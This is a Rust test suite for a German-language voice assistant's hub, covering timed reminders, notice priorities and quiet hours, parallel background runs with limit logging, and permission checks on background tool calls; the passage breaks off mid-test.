//! Requests, timer, lanes and tact in the hub, with a fake clock.

use std::path::PathBuf;

use chrono::TimeZone;
use protocol::{AudioPhase, Envelope, Lane, NoticePriority, VoiceInfo};

use super::*;
use crate::{
    clock::FakeClock,
    lanes::LaneRules,
    requests::{RequestCloseArgs, RequestOpenArgs, RequestUpdateArgs},
    snapshot::{BoxFuture, SnapshotOutcome, Snapshotter},
};

struct NoSnap;

impl Snapshotter for NoSnap {
    fn take(&self, _d: String, _u: String) -> BoxFuture<SnapshotOutcome> {
        Box::pin(async {
            SnapshotOutcome {
                taken: vec!["root#1".into(), "home#1".into()],
                errors: Vec::new(),
            }
        })
    }
}

struct F {
    hub: Hub,
    clock: Arc<FakeClock>,
    rx: mpsc::UnboundedReceiver<HubMsg>,
    dir: PathBuf,
    _tmp: Option<tempfile::TempDir>,
}

/// Berlin local time on 2026-12-02.
fn berlin(h: u32, m: u32, s: u32) -> DateTime<Utc> {
    chrono_tz::Europe::Berlin
        .with_ymd_and_hms(2026, 12, 2, h, m, s)
        .unwrap()
        .with_timezone(&Utc)
}

fn fixture_in(dir: Option<PathBuf>, at: DateTime<Utc>) -> F {
    let (tmp, dir) = match dir {
        Some(d) => (None, d),
        None => {
            let t = tempfile::tempdir().unwrap();
            let d = t.path().to_path_buf();
            (Some(t), d)
        }
    };
    let (handle, rx) = channel();
    let clock = Arc::new(FakeClock::new(at));
    let mut hub = Hub::new(
        Store::open(&dir).unwrap(),
        "Europe/Berlin".into(),
        Duration::from_millis(50),
        handle,
    )
    .unwrap()
    .with_snapshotter(Arc::new(NoSnap))
    .with_clock(clock.clone());
    hub.guardian_env = Some(guardian::Env {
        home: "/home/emma".into(),
        links: Vec::new(),
        secret_dirs: vec!["/home/emma/repo/secrets".into()],
        secret_files: Vec::new(),
        shield: None,
    });
    F {
        hub,
        clock,
        rx,
        dir,
        _tmp: tmp,
    }
}

fn fixture(at: DateTime<Utc>) -> F {
    fixture_in(None, at)
}

fn connect(f: &mut F, id: ClientId, role: Role, name: &str) -> mpsc::UnboundedReceiver<Envelope> {
    let (tx, mut rx) = mpsc::unbounded_channel();
    f.hub.handle(HubMsg::Connect {
        id,
        transport: "test",
        tx,
    });
    send(
        f,
        id,
        Event::Hello {
            role,
            name: name.into(),
            capabilities: Vec::new(),
        },
    );
    // welcome, and for surfaces the stage
    let welcome = rx.try_recv().unwrap();
    assert!(matches!(welcome.event, Event::Welcome { .. }));
    if role == Role::Surface {
        assert!(matches!(rx.try_recv().unwrap().event, Event::Stage { .. }));
    }
    rx
}

fn send(f: &mut F, id: ClientId, event: Event) {
    f.hub.handle(HubMsg::Incoming {
        id,
        envelope: Envelope::new(event),
    });
}

fn drain(rx: &mut mpsc::UnboundedReceiver<Envelope>) -> Vec<Event> {
    let mut v = Vec::new();
    while let Ok(e) = rx.try_recv() {
        v.push(e.event);
    }
    v
}

fn op(f: &mut F, op: AgendaOp) -> Result<String, String> {
    op_in(f, op, None)
}

/// A request or notice tool called from a thinker session of `lane`.
fn op_in(f: &mut F, op: AgendaOp, lane: Option<Lane>) -> Result<String, String> {
    let (reply, mut rx) = tokio::sync::oneshot::channel();
    f.hub.handle(HubMsg::Agenda { op, reply, lane });
    rx.try_recv().expect("answered at once")
}

fn tick_at(f: &mut F, at: DateTime<Utc>) {
    f.clock.set(at);
    f.hub.handle(HubMsg::AgendaTick);
}

fn advance(f: &mut F, secs: i64) {
    f.clock.advance(chrono::Duration::seconds(secs));
    f.hub.handle(HubMsg::AgendaTick);
}

fn notices_of(events: &[Event]) -> Vec<(String, NoticePriority)> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Notice { text, priority, .. } => Some((text.clone(), *priority)),
            _ => None,
        })
        .collect()
}

fn speaks_of(events: &[Event]) -> Vec<(String, String)> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Speak { turn_id, text, .. } => Some((turn_id.clone(), text.clone())),
            _ => None,
        })
        .collect()
}

/// `think`: turn id, lane, text, context, budget, request id, resume session.
type ThinkFields = (
    String,
    Lane,
    String,
    ThinkContext,
    Option<f64>,
    Option<String>,
    Option<String>,
);

fn thinks(events: &[Event]) -> Vec<ThinkFields> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Think {
                turn_id,
                text,
                context,
                lane,
                request_id,
                budget_usd,
                resume_session,
                ..
            } => Some((
                turn_id.clone(),
                *lane,
                text.clone(),
                context.clone(),
                *budget_usd,
                request_id.clone(),
                resume_session.clone(),
            )),
            _ => None,
        })
        .collect()
}

fn reminder(title: &str, wake_at: &str, remind: &str) -> AgendaOp {
    AgendaOp::RequestOpen(RequestOpenArgs {
        title: title.into(),
        next_step: "erinnern".into(),
        wake_at: Some(wake_at.into()),
        remind: Some(remind.into()),
        ..Default::default()
    })
}

fn background(title: &str) -> AgendaOp {
    AgendaOp::RequestOpen(RequestOpenArgs {
        title: title.into(),
        next_step: "nachsehen".into(),
        background: Some(true),
        ..Default::default()
    })
}

fn done(turn: &str, cost: Option<f64>, session: Option<&str>) -> Event {
    Event::ThinkDone {
        turn_id: turn.into(),
        cost_usd: cost,
        usage: Usage::default(),
        session_id: session.map(String::from),
        cancelled: false,
        tempo: None,
    }
}

fn conversation(f: &F) -> Vec<serde_json::Value> {
    std::fs::read_to_string(f.dir.join(crate::store::CONVERSATION_FILE))
        .unwrap_or_default()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect()
}

fn decisions(events: &[Event]) -> Vec<(String, bool, Option<String>)> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::PermissionDecision {
                request_id,
                allow,
                message,
                ..
            } => Some((request_id.clone(), *allow, message.clone())),
            _ => None,
        })
        .collect()
}

fn permission(id: &str, turn: &str, tool: &str, input: serde_json::Value) -> Event {
    Event::PermissionRequest {
        request_id: id.into(),
        turn_id: Some(turn.into()),
        tool: tool.into(),
        input,
        cwd: None,
    }
}

// ---- reminders and the timer ----

#[tokio::test]
async fn reminder_is_told_on_time_by_itself() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let text = op(
        &mut f,
        reminder(
            "Tabletten",
            "2026-12-02T12:02:00+01:00",
            "Denk an deine Tabletten.",
        ),
    )
    .unwrap();
    assert!(
        text.starts_with("Opened r1 „Tabletten“. Due 2026-12-02T12:02:00+01:00."),
        "{text}"
    );
    // in the past: an error with the current time
    let e = op(&mut f, reminder("x", "2026-12-02T11:00:00+01:00", "y")).unwrap_err();
    assert!(e.contains("it is now 2026-12-02T12:00:00+01:00"), "{e}");

    tick_at(&mut f, berlin(12, 1, 59));
    assert!(notices_of(&drain(&mut s)).is_empty());
    tick_at(&mut f, berlin(12, 2, 0));
    let ev = drain(&mut s);
    assert_eq!(
        notices_of(&ev),
        [(
            "Denk an deine Tabletten.".to_string(),
            NoticePriority::Urgent
        )]
    );
    let speaks = speaks_of(&ev);
    assert_eq!(speaks.len(), 1);
    assert_eq!(speaks[0].1, "Denk an deine Tabletten.");
    // the speech gets its own id and is closed so the sound service plays it to the end
    assert!(speaks[0].0.starts_with("notice-"));
    assert!(
        ev.iter()
            .any(|e| matches!(e, Event::Done { turn_id, .. } if *turn_id == speaks[0].0))
    );

    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.state, RequestState::Done);
    assert!(req.header.wake_at.is_none());
    assert!(
        req.history.last().unwrap().contains("Erinnerung fällig"),
        "{:?}",
        req.history
    );
    let conv = conversation(&f);
    assert_eq!(conv.last().unwrap()["kind"], "notice");
    assert_eq!(conv.last().unwrap()["role"], "assistant");
    assert_eq!(conv.last().unwrap()["text"], "Denk an deine Tabletten.");
    assert!(f.hub.agenda.notices.pending().is_empty());
    // not again
    advance(&mut f, 5);
    assert!(notices_of(&drain(&mut s)).is_empty());
}

#[tokio::test]
async fn missed_reminder_is_caught_up_after_a_restart() {
    let dir = tempfile::tempdir().unwrap();
    {
        let mut f = fixture_in(Some(dir.path().into()), berlin(14, 0, 0));
        op(
            &mut f,
            reminder(
                "Tabletten",
                "2026-12-02T15:00:00+01:00",
                "Denk an deine Tabletten.",
            ),
        )
        .unwrap();
    }
    // the computer was off from 14:30 to 16:20
    let mut f = fixture_in(Some(dir.path().into()), berlin(16, 20, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    f.hub.handle(HubMsg::AgendaTick);
    assert_eq!(
        notices_of(&drain(&mut s)),
        [(
            "Eigentlich um 15 Uhr: Denk an deine Tabletten.".to_string(),
            NoticePriority::Urgent
        )]
    );
}

#[tokio::test]
async fn a_queued_notice_survives_a_restart_of_the_core() {
    let dir = tempfile::tempdir().unwrap();
    {
        let mut f = fixture_in(Some(dir.path().into()), berlin(12, 0, 0));
        // nobody is there: it waits
        op(
            &mut f,
            AgendaOp::NoticeAdd(NoticeAddArgs {
                text: "Der Download ist fertig.".into(),
                priority: None,
            }),
        )
        .unwrap();
        advance(&mut f, 30);
        assert_eq!(f.hub.agenda.notices.pending().len(), 1);
    }
    let mut f = fixture_in(Some(dir.path().into()), berlin(12, 5, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    advance(&mut f, 6);
    assert_eq!(notices_of(&drain(&mut s)).len(), 1);
}

#[tokio::test]
async fn urgent_waits_for_the_recording_and_comes_after_the_sentences_of_a_spoken_turn() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut a = connect(&mut f, 2, Role::Surface, AUDIO_CLIENT);
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(
        &mut f,
        reminder(
            "Tabletten",
            "2026-12-02T12:01:00+01:00",
            "Denk an deine Tabletten.",
        ),
    )
    .unwrap();

    // the person holds the talk key when it is due
    send(
        &mut f,
        1,
        Event::Talk {
            action: TalkAction::Start,
        },
    );
    send(
        &mut f,
        2,
        Event::AudioState {
            phase: AudioPhase::Listening,
            detail: None,
            client_ref: None,
        },
    );
    tick_at(&mut f, berlin(12, 1, 0));
    assert!(notices_of(&drain(&mut s)).is_empty());
    send(
        &mut f,
        1,
        Event::Talk {
            action: TalkAction::Stop,
        },
    );
    send(
        &mut f,
        2,
        Event::AudioState {
            phase: AudioPhase::Transcribing,
            detail: None,
            client_ref: None,
        },
    );
    advance(&mut f, 1);
    assert!(
        notices_of(&drain(&mut s)).is_empty(),
        "transcribing counts as recording"
    );
    // the spoken question arrives and its answer is being spoken
    send(
        &mut f,
        2,
        Event::Ask {
            text: "Wie wird das Wetter?".into(),
            source: Source::Voice,
            client_ref: None,
            voice: Some(VoiceInfo {
                released_ts_ms: clock::now_ms(),
                audio_ms: 900,
                stt_ms: 200,
                play: true,
            }),
        },
    );
    let turn = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        Event::ThinkDelta {
            turn_id: turn.clone(),
            text: "Es wird sonnig. Und".into(),
        },
    );
    drain(&mut s);
    advance(&mut f, 1);
    let ev = drain(&mut s);
    assert_eq!(notices_of(&ev).len(), 1);
    // spoken in the turn: after „Es wird sonnig.“ and what is pending
    let sp = speaks_of(&ev);
    assert_eq!(
        sp,
        [
            (turn.clone(), "Und".to_string()),
            (turn.clone(), "Denk an deine Tabletten.".to_string())
        ]
    );
    drain(&mut a);
}

#[tokio::test]
async fn urgent_waits_while_a_finished_answer_still_sounds() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let _a = connect(&mut f, 2, Role::Surface, AUDIO_CLIENT);
    send(
        &mut f,
        2,
        Event::AudioState {
            phase: AudioPhase::Speaking,
            detail: None,
            client_ref: None,
        },
    );
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Achtung.".into(),
            priority: Some("urgent".into()),
        }),
    )
    .unwrap();
    advance(&mut f, 1);
    assert!(notices_of(&drain(&mut s)).is_empty());
    send(
        &mut f,
        2,
        Event::AudioState {
            phase: AudioPhase::Idle,
            detail: None,
            client_ref: None,
        },
    );
    assert_eq!(
        notices_of(&drain(&mut s)).len(),
        1,
        "right when the speech ends"
    );
}

#[tokio::test]
async fn normal_waits_for_the_turn_and_five_calm_seconds() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Hallo".into(),
            source: Source::Text,
            client_ref: None,
            voice: None,
        },
    );
    let turn = thinks(&drain(&mut t))[0].0.clone();
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Der Hof hat bis 14 Uhr offen.".into(),
            priority: None,
        }),
    )
    .unwrap();
    advance(&mut f, 20);
    assert!(notices_of(&drain(&mut s)).is_empty(), "a turn runs");
    send(&mut f, 3, done(&turn, None, None));
    advance(&mut f, 4);
    assert!(notices_of(&drain(&mut s)).is_empty(), "only 4 s calm");
    advance(&mut f, 1);
    assert_eq!(notices_of(&drain(&mut s)).len(), 1);
    // the main session hears of it with the next question
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Was hast du gerade gesagt?".into(),
            source: Source::Text,
            client_ref: None,
            voice: None,
        },
    );
    let text = thinks(&drain(&mut t))[0].2.clone();
    assert_eq!(
        text,
        "[Seit deiner letzten Antwort hast du von dir aus gesagt: „Der Hof hat bis 14 Uhr offen.“]\nWas hast du gerade gesagt?"
    );
    // the conversation record keeps the person's own words
    let conv = conversation(&f);
    assert!(conv.iter().any(|r| r["kind"] == "notice"));
}

#[tokio::test]
async fn quiet_hours_hold_normal_and_low_but_not_urgent() {
    let mut f = fixture(berlin(23, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Normal.".into(),
            priority: None,
        }),
    )
    .unwrap();
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Klein.".into(),
            priority: Some("low".into()),
        }),
    )
    .unwrap();
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Dringend.".into(),
            priority: Some("urgent".into()),
        }),
    )
    .unwrap();
    advance(&mut f, 60);
    assert_eq!(
        notices_of(&drain(&mut s)),
        [("Dringend.".to_string(), NoticePriority::Urgent)]
    );
    tick_at(&mut f, berlin(6, 59, 59) + chrono::Duration::days(1));
    assert!(notices_of(&drain(&mut s)).is_empty());
    tick_at(&mut f, berlin(7, 0, 0) + chrono::Duration::days(1));
    let ev = drain(&mut s);
    assert_eq!(
        notices_of(&ev),
        [
            ("Normal.".to_string(), NoticePriority::Normal),
            ("Klein.".to_string(), NoticePriority::Low)
        ]
    );
    let spoken: Vec<String> = speaks_of(&ev).into_iter().map(|(_, t)| t).collect();
    assert_eq!(spoken, ["Normal.", "Übrigens: Klein."]);
}

#[tokio::test]
async fn low_is_told_at_the_end_of_the_next_turn() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Heute Nacht habe ich aufgeräumt.".into(),
            priority: Some("low".into()),
        }),
    )
    .unwrap();
    advance(&mut f, 600);
    assert!(notices_of(&drain(&mut s)).is_empty(), "low alone waits");
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Guten Morgen".into(),
            source: Source::Voice,
            client_ref: None,
            voice: Some(VoiceInfo {
                released_ts_ms: clock::now_ms(),
                audio_ms: 900,
                stt_ms: 200,
                play: true,
            }),
        },
    );
    let turn = thinks(&drain(&mut t))[0].0.clone();
    send(
        &mut f,
        3,
        Event::ThinkDelta {
            turn_id: turn.clone(),
            text: "Guten Morgen!".into(),
        },
    );
    send(&mut f, 3, done(&turn, None, None));
    let ev = drain(&mut s);
    let sp: Vec<String> = speaks_of(&ev).into_iter().map(|(_, t)| t).collect();
    assert_eq!(
        sp,
        [
            "Guten Morgen!",
            "Übrigens: Heute Nacht habe ich aufgeräumt."
        ]
    );
    // done first, then the notice (the shell shows it after the answer)
    let done_at = ev
        .iter()
        .position(|e| matches!(e, Event::Done { .. }))
        .unwrap();
    let notice_at = ev
        .iter()
        .position(|e| matches!(e, Event::Notice { .. }))
        .unwrap();
    assert!(notice_at > done_at);
    assert!(f.hub.agenda.notices.pending().is_empty());
}

#[tokio::test]
async fn notices_pending_tells_and_marks_them() {
    let mut f = fixture(berlin(12, 0, 0));
    op(
        &mut f,
        AgendaOp::NoticeAdd(NoticeAddArgs {
            text: "Klein.".into(),
            priority: Some("low".into()),
        }),
    )
    .unwrap();
    let text = op(&mut f, AgendaOp::NoticesPending).unwrap();
    assert!(text.contains("- (low) Klein."), "{text}");
    assert!(
        op(&mut f, AgendaOp::NoticesPending)
            .unwrap()
            .starts_with("Nothing new")
    );
    assert!(
        op(
            &mut f,
            AgendaOp::NoticeAdd(NoticeAddArgs {
                text: " ".into(),
                priority: None
            })
        )
        .is_err()
    );
}

// ---- background runs ----

#[tokio::test]
async fn background_run_is_its_own_lane_and_ends_with_a_notice() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    // a main turn runs; in it the person hands something over
    send(
        &mut f,
        1,
        Event::Ask {
            text: "Kümmer dich um den Wertstoffhof".into(),
            source: Source::Text,
            client_ref: None,
            voice: None,
        },
    );
    let main = thinks(&drain(&mut t))[0].0.clone();
    drain(&mut s);
    let text = op(&mut f, background("Wertstoffhof")).unwrap();
    assert!(text.contains("background now"), "{text}");
    let th = thinks(&drain(&mut t));
    assert_eq!(
        th.len(),
        1,
        "the background run starts while the main turn runs"
    );
    let (bg, lane, prompt, ctx, budget, rid, resume) = th[0].clone();
    assert_eq!(lane, Lane::Background);
    assert_eq!(ctx.source, Source::Background);
    assert_eq!(budget, Some(0.5));
    assert_eq!(rid.as_deref(), Some("r1"));
    assert_eq!(resume, None);
    assert!(
        prompt.contains("Anliegen r1 („Wertstoffhof“)") && prompt.contains("## Verlauf"),
        "{prompt}"
    );

    // its text is not said, not spoken, not a turn of the person
    send(
        &mut f,
        3,
        Event::ThinkDelta {
            turn_id: bg.clone(),
            text: "Ich schaue nach.\n\nSamstags 8 bis 14 Uhr.".into(),
        },
    );
    let ev = drain(&mut s);
    assert!(
        ev.iter().all(|e| !matches!(
            e,
            Event::Say { .. } | Event::Speak { .. } | Event::Understood { .. } | Event::Done { .. }
        )),
        "{ev:?}"
    );
    // the person's barge-in does not touch it
    send(
        &mut f,
        1,
        Event::Talk {
            action: TalkAction::Start,
        },
    );
    let interrupts: Vec<String> = drain(&mut t)
        .into_iter()
        .filter_map(|e| match e {
            Event::Interrupt { turn_id } => Some(turn_id),
            _ => None,
        })
        .collect();
    assert_eq!(interrupts, std::slice::from_ref(&main));
    send(
        &mut f,
        1,
        Event::Talk {
            action: TalkAction::Stop,
        },
    );
    send(&mut f, 3, done(&main, None, None));
    drain(&mut s);

    send(&mut f, 3, done(&bg, Some(0.12), Some("sess-1")));
    let req = f.hub.agenda.requests.get("r1").unwrap();
    assert_eq!(req.header.cost_usd, 0.12);
    assert_eq!(req.header.session_id.as_deref(), Some("sess-1"));
    assert!(
        req.history
            .last()
            .unwrap()
            .contains("Hintergrund-Lauf fertig (0.12 $): Samstags 8 bis 14 Uhr."),
        "{:?}",
        req.history
    );
    // the main turn's done counts as activity; then 5 s calm
    advance(&mut f, 5);
    let ev = drain(&mut s);
    assert_eq!(
        notices_of(&ev),
        [("Samstags 8 bis 14 Uhr.".to_string(), NoticePriority::Normal)]
    );
    // the conversation has the main turn and the notice, no turn of the background run
    let conv = conversation(&f);
    assert!(conv.iter().all(|r| r["turn_id"] != serde_json::json!(bg)));

    // a later run of the same request resumes its session
    op(
        &mut f,
        AgendaOp::RequestUpdate(RequestUpdateArgs {
            id: "r1".into(),
            wake_at: Some("2026-12-02T13:00:00+01:00".into()),
            ..Default::default()
        }),
    )
    .unwrap();
    tick_at(&mut f, berlin(13, 0, 0));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].6.as_deref(), Some("sess-1"));
}

/// `notice` events: text, priority, kind.
fn notice_kinds(events: &[Event]) -> Vec<(String, NoticePriority, Option<String>)> {
    events
        .iter()
        .filter_map(|e| match e {
            Event::Notice {
                text,
                priority,
                kind,
                ..
            } => Some((text.clone(), *priority, kind.clone())),
            _ => None,
        })
        .collect()
}

#[tokio::test]
async fn three_background_runs_at_once_a_fourth_waits_and_its_wait_is_recorded() {
    let mut f = fixture(berlin(12, 0, 0));
    assert_eq!(f.hub.agenda.config.background_parallel, 3);
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    for title in ["Eins", "Zwei", "Drei", "Vier"] {
        op(&mut f, background(title)).unwrap();
    }
    let th = thinks(&drain(&mut t));
    assert_eq!(
        th.iter().map(|x| x.5.as_deref()).collect::<Vec<_>>(),
        [Some("r1"), Some("r2"), Some("r3")]
    );
    assert!(th.iter().all(|x| x.1 == Lane::Background));
    let r4 = f.hub.agenda.requests.get("r4").unwrap();
    assert!(r4.history.last().unwrap().contains(requests::RUN_PLANNED));
    // status: three work since 12:00, one waits
    let runs = f.hub.lane_runs_info();
    assert_eq!(
        runs.iter()
            .map(|r| (r.request_id.as_deref(), r.running))
            .collect::<Vec<_>>(),
        [
            (Some("r1"), true),
            (Some("r2"), true),
            (Some("r3"), true),
            (Some("r4"), false)
        ]
    );
    assert_eq!(runs[0].since, "2026-12-02T12:00:00+01:00");
    assert_eq!(runs[0].cost_usd, Some(0.0));
    assert!(crate::limits::read(&f.dir, None, None).is_empty());
    drain(&mut s);

    // 90 s later the second one is done: the fourth starts, its wait is written down
    advance(&mut f, 90);
    send(&mut f, 3, done(&th[1].0, Some(0.01), None));
    let th4 = thinks(&drain(&mut t));
    assert_eq!(th4.len(), 1);
    assert_eq!(th4[0].5.as_deref(), Some("r4"));
    let hits = crate::limits::read(&f.dir, None, None);
    assert_eq!(hits.len(), 1, "{hits:?}");
    let h = &hits[0];
    assert_eq!(h.limit, "background_parallel");
    assert_eq!(h.value, json!(3));
    assert_eq!(h.wanted, Some(json!(90)));
    assert_eq!(h.lane, Lane::Background);
    assert_eq!(h.request_id.as_deref(), Some("r4"));
    assert_eq!(h.turn_id.as_deref(), Some(th4[0].0.as_str()));
    assert!(
        h.detail.contains("„Vier“ musste 90 Sekunden warten"),
        "{}",
        h.detail
    );
    assert!(h.noticed);
    // shown at once, `low`, as a limit; nothing spoken
    f.hub.handle(HubMsg::AgendaTick);
    let ev = drain(&mut s);
    let n = notice_kinds(&ev);
    // the limit, and the result of „Zwei“ (calm enough: spoken)
    assert_eq!(n.len(), 2, "{n:?}");
    assert!(n[0].0.starts_with("Grenze erreicht: Die Arbeit an „Vier“"));
    assert_eq!(n[0].1, NoticePriority::Low);
    assert_eq!(n[0].2.as_deref(), Some("limit"));
    assert_eq!(
        n[1],
        (
            "Ich habe an „Zwei“ weitergearbeitet.".into(),
            NoticePriority::Normal,
            None
        )
    );
    let spoken: Vec<String> = speaks_of(&ev).into_iter().map(|x| x.1).collect();
    assert!(
        spoken.iter().all(|t| !t.contains("Grenze")),
        "a low limit is not spoken: {spoken:?}"
    );

    // the first and third end together: their results come one by one, each spoken
    send(&mut f, 3, done(&th[0].0, Some(0.01), None));
    send(&mut f, 3, done(&th[2].0, Some(0.01), None));
    let mut told = Vec::new();
    for _ in 0..3 {
        advance(&mut f, 6);
        let ev = drain(&mut s);
        let n = notice_kinds(&ev);
        assert!(n.len() <= 1, "one at a time: {n:?}");
        told.extend(n.into_iter().map(|x| x.0));
    }
    assert_eq!(
        told,
        [
            "Ich habe an „Eins“ weitergearbeitet.",
            "Ich habe an „Drei“ weitergearbeitet."
        ]
    );
}

#[tokio::test]
async fn a_request_has_one_run_at_a_time() {
    let mut f = fixture(berlin(12, 0, 0));
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    let first = thinks(&drain(&mut t));
    assert_eq!(first.len(), 1);
    // a second run of the same request waits for the first although there is room
    f.hub.plan_background_run("r1", Some("noch einmal"));
    op(&mut f, background("Zwei")).unwrap();
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r2"));
    send(&mut f, 3, done(&first[0].0, Some(0.01), None));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r1"));
    // that wait was not for a free place: no limit
    assert!(crate::limits::read(&f.dir, None, None).is_empty());
}

#[tokio::test]
async fn one_background_run_at_a_time_when_set_so() {
    let mut f = fixture(berlin(12, 0, 0));
    f.hub.agenda.config.background_parallel = 1;
    let _s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Eins")).unwrap();
    op(&mut f, background("Zwei")).unwrap();
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r1"));
    let r2 = f.hub.agenda.requests.get("r2").unwrap();
    assert!(r2.history.last().unwrap().contains(requests::RUN_PLANNED));
    send(&mut f, 3, done(&th[0].0, Some(0.01), None));
    let th = thinks(&drain(&mut t));
    assert_eq!(th.len(), 1);
    assert_eq!(th[0].5.as_deref(), Some("r2"));
}

#[tokio::test]
async fn limit_notices_once_per_limit_and_hour_low_ones_only_shown() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let stage = |n: usize| {
        crate::limits::LimitHit::new(
            crate::limits::STAGE_LIMITS,
            6,
            Lane::Main,
            format!("Ich wollte {n} Karten zeigen, es passen aber höchstens 6."),
        )
        .wanted(n)
    };
    assert!(f.hub.record_limit(stage(7)));
    // a second hit of the same limit within the hour: only in the file
    advance(&mut f, 600);
    assert!(!f.hub.record_limit(stage(8)));
    // another limit has its own hour; through the handle like any part of the core
    f.hub.handle(HubMsg::Limit {
        hit: crate::limits::LimitHit::new(
            crate::limits::CONFIRM_TIMEOUT,
            60,
            Lane::Main,
            "Auf meine Rückfrage kam keine Antwort.",
        ),
    });
    f.hub.handle(HubMsg::AgendaTick);
    let ev = drain(&mut s);
    let n = notice_kinds(&ev);
    assert_eq!(
        n.iter().map(|x| x.0.as_str()).collect::<Vec<_>>(),
        [
            "Grenze erreicht: Ich wollte 7 Karten zeigen, es passen aber höchstens 6.",
            "Grenze erreicht: Auf meine Rückfrage kam keine Antwort."
        ]
    );
    assert!(
        n.iter()
            .all(|x| x.1 == NoticePriority::Low && x.2.as_deref() == Some("limit"))
    );
    // low limit notices are shown, never spoken, also not later along with something else
    assert!(speaks_of(&ev).is_empty());
    advance(&mut f, 3000);
    assert!(f.hub.record_limit(stage(9)), "an hour after the first");
    advance(&mut f, 10);
    let ev = drain(&mut s);
    assert_eq!(notice_kinds(&ev).len(), 1);
    assert!(speaks_of(&ev).is_empty());
    assert!(f.hub.agenda.notices.pending().is_empty());
    let hits = crate::limits::read(&f.dir, None, None);
    assert_eq!(
        hits.iter().map(|h| h.noticed).collect::<Vec<_>>(),
        [true, false, true, true]
    );
    assert_eq!(hits[1].wanted, Some(json!(8)));
    // a money limit is `normal`: spoken after a calm moment
    f.hub.record_limit(crate::limits::LimitHit::new(
        crate::limits::DREAM_BUDGET_USD,
        1.0,
        Lane::Dream,
        "Der nächtliche Rückblick ist mit seinem Geld nicht fertig geworden.",
    ));
    advance(&mut f, 6);
    let ev = drain(&mut s);
    let n = notice_kinds(&ev);
    assert_eq!(n.len(), 1);
    assert_eq!(n[0].1, NoticePriority::Normal);
    assert_eq!(n[0].2.as_deref(), Some("limit"));
    assert_eq!(speaks_of(&ev).len(), 1);
}

#[tokio::test]
async fn background_guardian_asks_through_the_request() {
    let mut f = fixture(berlin(12, 0, 0));
    let mut s = connect(&mut f, 1, Role::Surface, "shell");
    let mut t = connect(&mut f, 3, Role::Thinker, "thinker");
    op(&mut f, background("Mail an Lena")).unwrap();
    let bg = thinks(&drain(&mut t))[0].0.clone();
    // reading is fine
    send(
        &mut f,
        3,
        permission("a", &bg, "Bash", json!({"command": "ls ~"})),
    );
    // outside: denied, with the way to ask
    send(
        &mut f,
        3,
        permission(
            "b",
            &bg,
            "mcp__claude_ai_Gmail__send_message",
            json!({"to": "lena"}),
        ),
    );
    // nothing on the stage
    send(
        &mut f,
        3,
        permission("c", &bg, "mcp__archentic__stage_show", json!({"cards": []})),
    );
    let d = decisions(&drain(&mut t));
    assert_eq!(d[0], ("a".into(), true, None));
    assert!(!d[1].1);
    let msg = d[1].2.clone().unwrap();
    assert!(
        msg.contains("request_update(id=\"r1\"") && msg.contains("state=\"waiting\""),
        "{msg}"
    );
    assert!(!d[2].1);
    // nobody was asked
    assert!(
        drain(&mut s)
            .iter()
            .all(|e| !matches!(e, Event::ConfirmRequest { .. }))
    );
    // a change: snapshot for the run, then allowed
    send(
        &mut f,
        3,
        permission("d", &bg, "Bash", json!({"command": "touch ~/notiz"})),
    );
    tokio::time::sleep(Duration::from_millis(20)).await;
    while let Ok(m) = f.rx.try_recv() {
        f.hub.handle(m);
    }
    let d = decisions(&drain(&mut t));
    assert_eq!(d, [("d".to_string(), true, None)]);
    let log = f.hub.store.read_actions(1).unwrap().pop().unwrap();
    assert_eq!(log.turn_id.as_deref(), Some(bg.as_str()));
    assert_eq!(log.snapshots, ["root#1", "home#1"]);

